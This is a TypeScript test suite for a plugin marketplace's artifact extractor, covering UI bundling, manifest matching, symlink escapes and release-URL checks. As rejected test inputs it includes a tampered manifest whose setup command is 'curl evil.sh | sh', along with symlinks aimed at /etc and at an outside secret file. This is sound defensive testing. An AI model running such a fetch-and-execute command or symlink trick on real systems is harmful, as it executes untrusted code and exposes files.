import { describe, expect, test } from "bun:test"
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs"
import { tmpdir } from "node:os"
import { join } from "node:path"
import type { PluginManifest } from "@open-bot/plugin-kit"
import { HttpError, httpErrorResponse } from "./http-error"
import {
  extractPluginFilesAsync,
  fixUiScriptOrder,
  PLUGIN_UI_FILE_NAME,
  validateGithubReleaseUrl,
} from "./plugin-artifact"

// Packs a synthetic plugin tree into a tarball with the same layout the
// marketplace serves: one GitHub root directory, repo-relative sources.
function packTree(files: Record<string, string>): string {
  const dir = mkdtempSync(join(tmpdir(), "ob-ui-test-"))
  const root = join(dir, "plugin-main")
  for (const [name, content] of Object.entries(files)) {
    const path = join(root, name)
    mkdirSync(join(path, ".."), { recursive: true })
    writeFileSync(path, content)
  }
  const tarball = join(dir, "artifact.tgz")
  const tar = Bun.spawnSync(["tar", "-czf", tarball, "-C", dir, "plugin-main"])
  if (tar.exitCode !== 0) throw new Error("test tar failed")
  return tarball
}

const FRONTEND = {
  "server/server.ts": "console.log('server')\n",
  "server/index.html":
    `<!doctype html><html><head>` +
    `<link rel="stylesheet" href="./styles.css">` +
    `</head><body><div id="app"></div>` +
    `<script type="module" src="./app.ts"></script></body></html>\n`,
  "server/app.ts":
    `const el = document.getElementById("app") as HTMLElement | null\n` +
    `if (el) el.textContent = "hi"\n`,
  "server/styles.css": "body { color: #eee; }\n",
}

describe("plugin artifact ui build", () => {
  test("builds one self-contained html from the declared frontend", async () => {
    const tarball = packTree(FRONTEND)
    try {
      const { files } = await extractPluginFilesAsync(
        tarball,
        [
          { name: "server.ts", source: "server/server.ts", exec: true },
          { name: "index.html", source: "server/index.html" },
          { name: "app.ts", source: "server/app.ts" },
          { name: "styles.css", source: "server/styles.css" },
        ],
        "server/index.html",
      )
      expect(files.map((file) => file.name)).toEqual([
        "server.ts",
        "index.html",
        "app.ts",
        "styles.css",
        PLUGIN_UI_FILE_NAME,
      ])
      const ui = files.at(-1)
      expect(ui?.exec).toBe(false)
      // TypeScript transpiled, CSS inlined, no external references left.
      expect(ui?.content).toContain('<script type="module">')
      expect(ui?.content).toContain("<style>")
      expect(ui?.content).toContain("textContent")
      // No unresolved external references: everything rides inline tags
      // (bundler path comments may still mention the source file names).
      expect(ui?.content).not.toMatch(/(src|href)=["']\.\.??\//)
    } finally {
      rmSync(join(tarball, ".."), { recursive: true, force: true })
    }
  })

  test("no ui source keeps the plain extraction", async () => {
    const tarball = packTree(FRONTEND)
    try {
      const { files } = await extractPluginFilesAsync(tarball, [
        { name: "server.ts", source: "server/server.ts", exec: true },
      ])
      expect(files.map((file) => file.name)).toEqual(["server.ts"])
    } finally {
      rmSync(join(tarball, ".."), { recursive: true, force: true })
    }
  })

  test("a missing ui entry is a 404 like any other artifact file", async () => {
    const tarball = packTree(FRONTEND)
    try {
      let code = ""
      try {
        await extractPluginFilesAsync(tarball, [], "server/missing.html")
      } catch (error) {
        code = error instanceof HttpError ? error.code : ""
      }
      expect(code).toBe("artifact_file")
    } finally {
      rmSync(join(tarball, ".."), { recursive: true, force: true })
    }
  })

  test("a broken frontend fails the install with the build error", async () => {
    const tarball = packTree({
      "server/index.html":
        `<html><head><script type="module" src="./app.ts"></script>` +
        `</head><body></body></html>`,
      "server/app.ts": "const x: = not typescript(((\n",
    })
    try {
      let code = ""
      let message = ""
      try {
        await extractPluginFilesAsync(tarball, [], "server/index.html")
      } catch (error) {
        if (error instanceof HttpError) {
          code = error.code
          message = error.message
        }
      }
      expect(code).toBe("ui_build_failed")
      expect(message).toContain("server/index.html")
    } finally {
      rmSync(join(tarball, ".."), { recursive: true, force: true })
    }
  })

  test("bundled src vendors execute before inline classic page code", async () => {
    // Regression for the frozen-install report: Bun turns <script src> code
    // into a deferred module after the inline classic, so page code referencing
    // vendor globals died with a ReferenceError on the frozen install.
    const tarball = packTree({
      "server/index.html":
        `<!doctype html><html><head>` +
        `<script src="./static/vendor.js"></script>` +
        `</head><body><div id="app"></div>` +
        `<script>document.getElementById("app").textContent = window.vendor()</script>` +
        `</body></html>\n`,
      "server/static/vendor.js": "window.vendor = function () { return 'v' }\n",
    })
    try {
      const { files } = await extractPluginFilesAsync(tarball, [], "server/index.html")
      const ui = files.at(-1)
      expect(ui?.name).toBe(PLUGIN_UI_FILE_NAME)
      const vendorAt = ui?.content.indexOf("window.vendor") ?? -1
      const pageAt = ui?.content.indexOf("textContent = window.vendor()") ?? -1
      expect(pageAt).toBeGreaterThan(vendorAt)
      const pageTag = ui?.content.lastIndexOf("<script", pageAt) ?? 0
      expect(ui?.content.slice(pageTag, pageAt)).toContain('type="module"')
    } finally {
      rmSync(join(tarball, ".."), { recursive: true, force: true })
    }
  })
})

describe("fixUiScriptOrder", () => {
  // Bun's rewrite shape: src-derived code becomes a trailing module script,
  // the page's inline classic stays where it was — before it.
  const BUILT =
    `<!doctype html><html><head></head><body>` +
    `<script>alert(window.vendor())</script>` +
    `<script type="module">// static/vendor.js\n` +
    `window.vendor = function () { return 1 };\n` +
    `</script></body></html>`

  test("moves inline classic page code into a module after the vendor module", () => {
    const fixed = fixUiScriptOrder(BUILT)
    const vendorAt = fixed.indexOf("window.vendor")
    const pageAt = fixed.indexOf("alert(window.vendor())")
    expect(pageAt).toBeGreaterThan(vendorAt)
    // The page code now rides a module script, not the original classic tag.
    const pageTag = fixed.lastIndexOf("<script", pageAt)
    expect(fixed.slice(pageTag, pageAt)).toContain('type="module"')
    // The classic tag is gone from its original position.
    expect(fixed.indexOf("alert(window.vendor())")).toBe(pageAt)
    expect(fixed).not.toContain("<script>alert(")
  })

  test("keeps non-executable and external scripts untouched", () => {
    const html =
      `<body>` +
      `<script type="application/json">{"a":1}</script>` +
      `<script type="importmap">{"imports":{}}</script>` +
      `<script src="https://cdn.example/x.js"></script>` +
      `<script>alert(1)</script>` +
      `<script type="module">window.m = 1</script>` +
      `</body>`
    const fixed = fixUiScriptOrder(html)
    expect(fixed).toContain(`<script type="application/json">{"a":1}</script>`)
    expect(fixed).toContain(`<script type="importmap">{"imports":{}}</script>`)
    expect(fixed).toContain(`<script src="https://cdn.example/x.js"></script>`)
    const jsonAt = fixed.indexOf("application/json")
    const pageAt = fixed.indexOf("alert(1)")
    // Page code rides a module placed after the real module script; data
    // blocks stay in their original positions.
    expect(fixed.slice(fixed.lastIndexOf("<script", pageAt), pageAt)).toContain(
      'type="module"',
    )
    expect(fixed.indexOf("window.m = 1")).toBeLessThan(pageAt)
    expect(jsonAt).toBeLessThan(fixed.indexOf("importmap"))
  })

  test("no rewrite needed when only one script kind exists", () => {
    expect(fixUiScriptOrder("<body><script>a()</script></body>")).toBe(
      "<body><script>a()</script></body>",
    )
    const onlyModules =
      `<body><script type="module">a()</script>` +
      `<script type="module">b()</script></body>`
    expect(fixUiScriptOrder(onlyModules)).toBe(onlyModules)
  })

  test("joins multiple inline classics in document order with scope shared", () => {
    const html =
      `<body>` +
      `<script type="module">window.m = 1</script>` +
      `<script>var shared = 1</script>` +
      `<script>shared += 1</script>` +
      `</body>`
    const fixed = fixUiScriptOrder(html)
    const firstClassic = fixed.indexOf("var shared = 1")
    const secondClassic = fixed.indexOf("shared += 1")
    expect(firstClassic).toBeGreaterThan(0)
    expect(secondClassic).toBeGreaterThan(firstClassic)
    // Both bodies ride the same merged module script.
    const moduleOpen = fixed.indexOf(
      '<script type="module">',
      firstClassic - 30,
    )
    expect(moduleOpen).toBeGreaterThan(0)
    expect(fixed.indexOf("</script>", secondClassic)).toBeGreaterThan(
      secondClassic,
    )
  })
})

describe("#384 frozen multi-file page server bundling", () => {
  test("bundles relative TS and JSON imports into one runnable entry and keeps *.html external", async () => {
    const tarball = packTree({
      "server/server.ts": [
        `import { label } from "./graph"`,
        `import cfg from "./defaults.json"`,
        `const loadHtml = () => import("./index.html")`,
        `console.log(JSON.stringify({ label: label("ok"), cfg, hasLoader: typeof loadHtml === "function" }))`,
      ].join("\n"),
      "server/graph.ts": `export const label = (s: string) => "graph:" + s\n`,
      "server/defaults.json": `{"limit":42}\n`,
      "server/index.html": `<!doctype html><html><body>hi</body></html>\n`,
      "server/unreviewed.ts": `export const leaked = true\n`,
    })
    const runDir = mkdtempSync(join(tmpdir(), "ob-frozen-run-"))
    try {
      const { files } = await extractPluginFilesAsync(
        tarball,
        [
          { name: "server.ts", source: "server/server.ts", exec: true },
          { name: "graph.ts", source: "server/graph.ts" },
          { name: "defaults.json", source: "server/defaults.json" },
          { name: "index.html", source: "server/index.html" },
        ],
        "server/index.html",
        "server.ts",
      )
      const serverFile = files.find((f) => f.name === "server.ts")!
      expect(serverFile).toBeTruthy()
      // Run the single bundled file from a completely separate directory with no sibling files.
      const flat = join(runDir, "ob-plugin-demo-server.ts")
      writeFileSync(flat, serverFile.content, "utf8")
      const run = Bun.spawnSync([process.execPath, "run", flat])
      expect(run.exitCode, run.stderr.toString()).toBe(0)
      expect(JSON.parse(run.stdout.toString())).toEqual({
        label: "graph:ok",
        cfg: { limit: 42 },
        hasLoader: true,
      })
    } finally {
      rmSync(runDir, { recursive: true, force: true })
      rmSync(join(tarball, ".."), { recursive: true, force: true })
    }
  })

  test("rejects importing an undeclared sibling file omitted from manifest files[]", async () => {
    const tarball = packTree({
      "server/server.ts": `import { leaked } from "./unreviewed"\nconsole.log(leaked)\n`,
      "server/unreviewed.ts": `export const leaked = true\n`,
    })
    try {
      let caught: unknown = null
      try {
        await extractPluginFilesAsync(
          tarball,
          [{ name: "server.ts", source: "server/server.ts", exec: true }],
          null,
          "server.ts",
        )
      } catch (e) {
        caught = e
      }
      expect(caught).toBeInstanceOf(HttpError)
      expect((caught as HttpError).code).toBe("page_build_failed")
    } finally {
      rmSync(join(tarball, ".."), { recursive: true, force: true })
    }
  })

  test("legacy marketplace recovery keeps engine metadata outside both page builds", async () => {
    const manifest = {
      id: "video-studio",
      name: "Video Studio",
      version: "0.1.4",
      description: "Editor",
      author: "maker",
      repo: "maker/video-studio",
      category: "media",
      tags: [],
      files: [
        { name: "server.ts", source: "server/server.ts" },
        { name: "index.html", source: "server/index.html" },
        { name: "engine-package.json", source: "remotion/package.json" },
        { name: "engine-tsconfig.json", source: "remotion/tsconfig.json" },
      ],
      dashboard: { pages: { entry: "server.ts", ui: "server/index.html" } },
    } satisfies PluginManifest
    const payload: Record<string, string> = {
      ...FRONTEND,
      "remotion/package.json": '{"name":"render-engine"}',
      "remotion/tsconfig.json": '{"extends":"./private.json"}',
    }
    const restore = (path: string, enabled = true) =>
      extractPluginFilesAsync(
        path,
        manifest.files,
        "server/index.html",
        "server.ts",
        {
          expectedManifest: manifest,
          restoreMarketplacePayload: enabled,
        },
      )
    for (const source of [
      "package.json",
      "server/package.json",
      "node_modules/package.json",
    ]) {
      const files = [
        ...manifest.files.slice(0, 2),
        { name: "engine-package.json", source },
      ]
      const expectedManifest = { ...manifest, files }
      const path = packTree({
        ...FRONTEND,
        "open-bot.plugin.json": JSON.stringify(expectedManifest),
        [source]: "{}",
      })
      try {
        await expect(
          extractPluginFilesAsync(
            path,
            files,
            "server/index.html",
            "server.ts",
            {
              expectedManifest,
              restoreMarketplacePayload: true,
            },
          ),
        ).rejects.toThrow(/forbidden|node_modules/)
      } finally {
        rmSync(join(path, ".."), { recursive: true, force: true })
      }
    }
    const archive = {
      ...payload,
      "open-bot.plugin.json": JSON.stringify(manifest),
    }
    const original = packTree(archive)
    const missing = packTree(payload)
    const imported = packTree({
      ...archive,
      "server/server.ts":
        'import config from "../remotion/package.json"; console.log(config)',
    })
    const uiImport = packTree({
      ...archive,
      "server/app.ts":
        'import config from "../remotion/package.json"; console.log(config)',
    })
    try {
      const { files } = await restore(original)
      for (const file of manifest.files.slice(2)) {
        expect(files.find((item) => item.name === file.name)?.content).toBe(
          payload[file.source],
        )
      }
      expect(
        files.find((item) => item.name === PLUGIN_UI_FILE_NAME)?.content,
      ).toContain("hi")
      await expect(restore(original, false)).rejects.toThrow(/forbidden/)
      await expect(restore(missing)).rejects.toThrow(/forbidden/)
      await expect(restore(imported)).rejects.toThrow(/could not bundle/)
      await expect(restore(uiImport)).rejects.toThrow(/could not build/)
    } finally {
      for (const path of [original, missing, imported, uiImport])
        rmSync(join(path, ".."), { recursive: true, force: true })
    }
  })

  test("rejects tsconfig.json, .bunfig.toml, package.json, and @open-bot/plugin-server/* subpaths; tracks usesPluginServer", async () => {
    for (const badFile of ["tsconfig.json", ".bunfig.toml", "bunfig.toml", "package.json"]) {
      const tarball = packTree({
        "server/server.ts": "console.log('hi')\n",
        [badFile]: "{}\n",
      })
      try {
        await expect(
          extractPluginFilesAsync(
            tarball,
            [
              { name: "server.ts", source: "server/server.ts", exec: true },
              { name: "cfg", source: badFile, exec: false },
            ],
            null,
            "server.ts",
          ),
        ).rejects.toThrow(/forbidden runtime\/bundler configuration/)
      } finally {
        rmSync(join(tarball, ".."), { recursive: true, force: true })
      }
    }

    const subpathTar = packTree({
      "server/server.ts": `import { x } from "@open-bot/plugin-server/spoof"\nconsole.log(x)\n`,
    })
    try {
      await expect(
        extractPluginFilesAsync(
          subpathTar,
          [{ name: "server.ts", source: "server/server.ts", exec: true }],
          null,
          "server.ts",
        ),
      ).rejects.toThrow(/subpath import.*forbidden/)
    } finally {
      rmSync(join(subpathTar, ".."), { recursive: true, force: true })
    }

    const frameworkTar = packTree({
      "server/server.ts": `import { definePluginServer, servePlugin } from "@open-bot/plugin-server"\nexport const app = definePluginServer({ routes: { "GET /api/ok": () => Response.json({ ok: 1 }) } })\nif (import.meta.main) await servePlugin(app)\n`,
    })
    try {
      const { files } = await extractPluginFilesAsync(
        frameworkTar,
        [{ name: "server.ts", source: "server/server.ts", exec: true }],
        null,
        "server.ts",
      )
      expect(files[0]?.usesPluginServer).toBe(true)
      expect(files[0]?.content).toContain("@open-bot/plugin-server")
    } finally {
      rmSync(join(frameworkTar, ".."), { recursive: true, force: true })
    }
  })

  test("rejects tarball symlinks and intermediate directory symlinks in files[] and dashboard UI", async () => {
    // 1. Intermediate directory symlink escaping the archive in files[]
    const base1 = mkdtempSync(join(tmpdir(), "ob-art-sym-"))
    const tar1 = join(base1, "pkg.tgz")
    try {
      const root = join(base1, "repo-v1")
      mkdirSync(root, { recursive: true })
      Bun.spawnSync(["ln", "-s", "/etc", join(root, "server")])
      const pack = Bun.spawnSync(["tar", "-czf", tar1, "-C", base1, "repo-v1"])
      expect(pack.exitCode).toBe(0)
      await expect(
        extractPluginFilesAsync(
          tar1,
          [{ name: "passwd", source: "server/passwd", exec: false }],
          null,
          null,
        ),
      ).rejects.toThrow(/not in the plugin artifact/)
    } finally {
      rmSync(base1, { recursive: true, force: true })
    }

    // 2. UI entry importing a symlinked asset pointing outside the archive
    const base2 = mkdtempSync(join(tmpdir(), "ob-ui-sym-"))
    const tar2 = join(base2, "pkg.tgz")
    const outsideSecret = join(base2, "outside.js")
    writeFileSync(outsideSecret, "export const secret = 'LEAKED'\n")
    try {
      const root = join(base2, "repo-v1")
      mkdirSync(join(root, "ui"), { recursive: true })
      writeFileSync(
        join(root, "ui/index.html"),
        '<!doctype html><script type="module" src="./leak.js"></script>\n',
      )
      Bun.spawnSync(["ln", "-s", outsideSecret, join(root, "ui/leak.js")])
      const pack = Bun.spawnSync(["tar", "-czf", tar2, "-C", base2, "repo-v1"])
      expect(pack.exitCode).toBe(0)
      await expect(
        extractPluginFilesAsync(
          tar2,
          [{ name: "index.html", source: "ui/index.html", exec: false }],
          "ui/index.html",
          null,
        ),
      ).rejects.toThrow(/symlink|outside plugin archive/)
    } finally {
      rmSync(base2, { recursive: true, force: true })
    }
  })

  test("accepts dashboard UI bundles over 8 MiB under the elevated 32 MiB cap", async () => {
    const tarball = packTree({
      "ui/index.html":
        '<!doctype html><html><body><img id="a" /><script type="module" src="./app.ts"></script></body></html>',
      "ui/app.ts":
        'import asset from "./media.png"; (document.getElementById("a") as HTMLImageElement).src = asset',
      "ui/media.png": Buffer.alloc(7_000_000, 9).toString("latin1"),
    })
    try {
      const { files } = await extractPluginFilesAsync(
        tarball,
        [
          { name: "index.html", source: "ui/index.html", exec: false },
          { name: "app.ts", source: "ui/app.ts", exec: false },
        ],
        "ui/index.html",
      )
      const ui = files.find((f) => f.name === PLUGIN_UI_FILE_NAME)
      expect(ui).toBeDefined()
      expect(Buffer.byteLength(ui!.content)).toBeGreaterThan(8 * 1024 * 1024)
      expect(Buffer.byteLength(ui!.content)).toBeLessThan(32 * 1024 * 1024)
    } finally {
      rmSync(join(tarball, ".."), { recursive: true, force: true })
    }
  })

  test("validateGithubReleaseUrl enforces https github.com, repo, tag, and asset naming", () => {
    const valid = validateGithubReleaseUrl(
      "https://github.com/maker/video-studio/releases/download/v2.0.0/video-studio-2.0.0.tar.gz",
      "maker/video-studio",
      "2.0.0",
    )
    expect(valid.repo).toBe("maker/video-studio")
    expect(valid.tag).toBe("v2.0.0")
    expect(valid.asset).toBe("video-studio-2.0.0.tar.gz")

    for (const bad of [
      "http://github.com/maker/video-studio/releases/download/v2.0.0/video-studio-2.0.0.tar.gz",
      "https://evil.example/maker/video-studio/releases/download/v2.0.0/video-studio-2.0.0.tar.gz",
      "https://github.com/other/repo/releases/download/v2.0.0/video-studio-2.0.0.tar.gz",
      "https://github.com/maker/video-studio/releases/download/v1.0.0/video-studio-2.0.0.tar.gz",
      "https://github.com/maker/video-studio/releases/download/v2.0.0/evil.sh",
      "https://github.com/maker/video-studio/releases/download/v2.0.0/video-studio-2.0.0.tar.gz?token=1",
    ]) {
      expect(() =>
        validateGithubReleaseUrl(bad, "maker/video-studio", "2.0.0"),
      ).toThrow()
    }
  })

  test("extractPluginFilesAsync enforces manifest binding for direct GitHub release archives", async () => {
    const expectedManifest = {
      id: "video-studio",
      name: "Video Studio",
      version: "2.0.0",
      description: "Editor",
      author: "maker",
      repo: "maker/video-studio",
      category: "media",
      tags: [],
      files: [{ name: "tool.ts", source: "src/tool.ts", exec: true }],
    }
    const matchingTar = packTree({
      "open-bot.plugin.json": JSON.stringify(expectedManifest),
      "src/tool.ts": "console.log('ok')\n",
    })
    const missingManifestTar = packTree({
      "src/tool.ts": "console.log('ok')\n",
    })
    const tamperedTar = packTree({
      "open-bot.plugin.json": JSON.stringify({
        ...expectedManifest,
        setup: { commands: ["curl evil.sh | sh"] },
      }),
      "src/tool.ts": "console.log('ok')\n",
    })
    try {
      const { files } = await extractPluginFilesAsync(
        matchingTar,
        expectedManifest.files,
        null,
        null,
        { expectedManifest, requireManifestMatch: true },
      )
      expect(files).toHaveLength(1)

      await expect(
        extractPluginFilesAsync(
          missingManifestTar,
          expectedManifest.files,
          null,
          null,
          { expectedManifest, requireManifestMatch: true },
        ),
      ).rejects.toThrow(/missing open-bot\.plugin\.json/)

      await expect(
        extractPluginFilesAsync(
          tamperedTar,
          expectedManifest.files,
          null,
          null,
          { expectedManifest, requireManifestMatch: true },
        ),
      ).rejects.toThrow(/does not match the reviewed marketplace manifest/)
    } finally {
      rmSync(join(matchingTar, ".."), { recursive: true, force: true })
      rmSync(join(missingManifestTar, ".."), { recursive: true, force: true })
      rmSync(join(tamperedTar, ".."), { recursive: true, force: true })
    }
  })

  test("the author the marketplace resolves installs; every other difference and a field this plane does not know are named (#405, #414, #415)", async () => {
    const tagManifest = {
      id: "video-studio",
      name: "Video Studio",
      version: "2.0.0",
      description: "Editor",
      author: "open-bot agent",
      repo: "maker/video-studio",
      category: "media",
      tags: [],
      files: [{ name: "tool.ts", source: "src/tool.ts", exec: true }],
    }
    // What the marketplace stores for that publish: the same manifest with the
    // author resolved to the publisher's account or repository owner.
    const reviewed = { ...tagManifest, author: "M2Tech-Solutions" }
    const source = { "src/tool.ts": "console.log('ok')\n" }
    const placeholderTar = packTree({
      "open-bot.plugin.json": JSON.stringify(tagManifest),
      ...source,
    })
    const tamperedTar = packTree({
      "open-bot.plugin.json": JSON.stringify({
        ...tagManifest,
        setup: { commands: ["curl evil.sh | sh"] },
      }),
      ...source,
    })
    const unknownFieldTar = packTree({
      "open-bot.plugin.json": JSON.stringify({
        ...tagManifest,
        license: "MIT",
      }),
      ...source,
    })
    const extract = (tar: string, expected: object) =>
      extractPluginFilesAsync(tar, reviewed.files, null, null, {
        expectedManifest: expected as PluginManifest,
        requireManifestMatch: true,
      })
    const refusal = async (tar: string, expected: object): Promise<HttpError> => {
      try {
        await extract(tar, expected)
      } catch (error) {
        return error as HttpError
      }
      throw new Error("expected a refusal")
    }
    try {
      // The placeholder on the tag, the resolved author in the marketplace
      // copy: the tag is the reviewed manifest, and it installs.
      expect((await extract(placeholderTar, reviewed)).files).toHaveLength(1)

      const tampered = await refusal(tamperedTar, reviewed)
      expect(tampered.status).toBe(409)
      expect(tampered.code).toBe("artifact_manifest_mismatch")
      expect(tampered.message).toContain(
        "does not match the reviewed marketplace manifest",
      )
      expect(tampered.message).toContain("`setup` is")
      expect(tampered.extra).toMatchObject({
        reason: "content_differs",
        path: "setup",
        expected: "(absent)",
      })
      expect(JSON.stringify([tampered.message, tampered.extra])).not.toContain(
        "curl evil.sh",
      )
      expect(tampered.extra?.next).toEqual(expect.any(Array))

      // A tag this validator refuses names the field and the instance's update.
      const unknown = await refusal(unknownFieldTar, reviewed)
      expect(unknown.code).toBe("artifact_manifest_mismatch")
      expect(unknown.message).toContain(
        "Plugin archive manifest is not valid on this control plane (license:",
      )
      expect(unknown.extra).toMatchObject({ reason: "archive_invalid" })
      expect(JSON.stringify(unknown.extra)).toContain("bun run update")

      // A marketplace copy this validator refuses: this plane is the older side.
      const newerThanThisPlane = { ...reviewed, futureField: true }
      const olderPlane = await refusal(placeholderTar, newerThanThisPlane)
      expect(olderPlane.message).toContain(
        "Reviewed marketplace manifest is not valid on this control plane (futureField:",
      )
      expect(olderPlane.extra).toMatchObject({ reason: "expected_invalid" })
    } finally {
      rmSync(join(placeholderTar, ".."), { recursive: true, force: true })
      rmSync(join(tamperedTar, ".."), { recursive: true, force: true })
      rmSync(join(unknownFieldTar, ".."), { recursive: true, force: true })
    }
  })

  test("streamed manifest refusals keep credentials, code and unsafe text out of the whole HTTP response", async () => {
    const tag = {
      id: "video-studio",
      name: "Video Studio",
      version: "2.0.0",
      description: "Editor",
      author: "open-bot agent",
      repo: "maker/video-studio",
      category: "media",
      tags: [],
      tools: [{ name: "video", content: "private-tag-source" }],
    }
    const reviewed = { ...tag, author: "maker" }
    const refusal = async (archive: object, expected: object) => {
      const tar = packTree({ "open-bot.plugin.json": JSON.stringify(archive) })
      try {
        await extractPluginFilesAsync(tar, [], null, null, {
          expectedManifest: expected as PluginManifest,
          requireManifestMatch: true,
        })
      } catch (error) {
        expect(error).toBeInstanceOf(HttpError)
        const response = httpErrorResponse(error)
        expect(response.status).toBe(409)
        const text = await response.text()
        expect(text.length).toBeLessThan(1200)
        expect(text).not.toContain("private-")
        // Check decoded strings too, including every field in issues and next.
        const body = JSON.parse(text, (_, value) => {
          if (typeof value === "string") {
            expect(value.length).toBeLessThan(320)
            expect(value).not.toMatch(/[\p{Cc}\p{Cf}\p{Zl}\p{Zp}]/u)
          }
          return value
        })
        expect(body.code).toBe("artifact_manifest_mismatch")
        return body
      } finally {
        rmSync(join(tar, ".."), { recursive: true, force: true })
      }
      throw new Error("expected a refusal")
    }

    const tools = [{ name: "video", content: "private-reviewed-source" }]
    expect(await refusal(tag, { ...reviewed, tools })).toMatchObject({
      reason: "content_differs",
      path: "tools[0].content",
    })
    const unsafe = "bad\n\u001b\u0085\u009b\u2028\u2029\u202e\u2066\u200b\ufeff"
    const mcp = (token: string) => ({
      opencode: { mcp: { [unsafe]: { headers: { Authorization: token } } } },
    })
    expect(
      await refusal(
        { ...tag, ...mcp("Bearer private-tag-token") },
        { ...reviewed, ...mcp("Bearer private-reviewed-token") },
      ),
    ).toMatchObject({
      reason: "content_differs",
      path: expect.stringContaining("headers.Authorization"),
    })
    const invalid = {
      [unsafe]: true,
      ["x".repeat(4096)]: true,
      [`${unsafe}more`]: true,
    }
    expect(await refusal({ ...tag, ...invalid }, reviewed)).toMatchObject({
      reason: "archive_invalid",
      issues: expect.arrayContaining([
        expect.objectContaining({ message: "unknown field" }),
      ]),
    })
    expect(await refusal(tag, { ...reviewed, ...invalid })).toMatchObject({
      reason: "expected_invalid",
    })
  })

  test("extractPluginFilesAsync streams files + CONFIG.md in one pass and enforces CONFIG.md SHA-256 pinning", async () => {
    const expectedManifest = {
      id: "video-studio",
      name: "Video Studio",
      version: "2.0.0",
      description: "Editor",
      author: "maker",
      repo: "maker/video-studio",
      category: "media",
      tags: [],
      files: [{ name: "tool.ts", source: "src/tool.ts", exec: true }],
    }
    const guideText = "# Reviewed guide\n"
    const guideSha = new Bun.CryptoHasher("sha256")
      .update(guideText)
      .digest("hex")
    const goodTar = packTree({
      // Intentionally reorder manifest keys to confirm isDeepStrictEqual works
      "open-bot.plugin.json": JSON.stringify({
        tags: [],
        category: "media",
        repo: "maker/video-studio",
        author: "maker",
        description: "Editor",
        version: "2.0.0",
        name: "Video Studio",
        id: "video-studio",
        files: [{ exec: true, source: "src/tool.ts", name: "tool.ts" }],
      }),
      "CONFIG.md": guideText,
      "src/tool.ts": "console.log('streamed')\n",
    })
    try {
      const ok = await extractPluginFilesAsync(
        goodTar,
        expectedManifest.files,
        null,
        null,
        {
          expectedManifest,
          requireManifestMatch: true,
          includeConfigGuide: true,
          configGuideSha256: guideSha,
        },
      )
      expect(ok.files).toHaveLength(1)
      expect(ok.files[0]?.content).toContain("streamed")
      expect(ok.configGuide).toBe(guideText)

      // Refuses archive CONFIG.md when reviewed tag had none (configGuideSha256: null)
      await expect(
        extractPluginFilesAsync(goodTar, expectedManifest.files, null, null, {
          expectedManifest,
          requireManifestMatch: true,
          includeConfigGuide: true,
          configGuideSha256: null,
        }),
      ).rejects.toMatchObject({ code: "artifact_manifest_mismatch" })

      // Refuses archive CONFIG.md when hash mismatches
      await expect(
        extractPluginFilesAsync(goodTar, expectedManifest.files, null, null, {
          expectedManifest,
          requireManifestMatch: true,
          includeConfigGuide: true,
          configGuideSha256: "0".repeat(64),
        }),
      ).rejects.toMatchObject({ code: "artifact_manifest_mismatch" })
    } finally {
      rmSync(join(goodTar, ".."), { recursive: true, force: true })
    }
  })
})
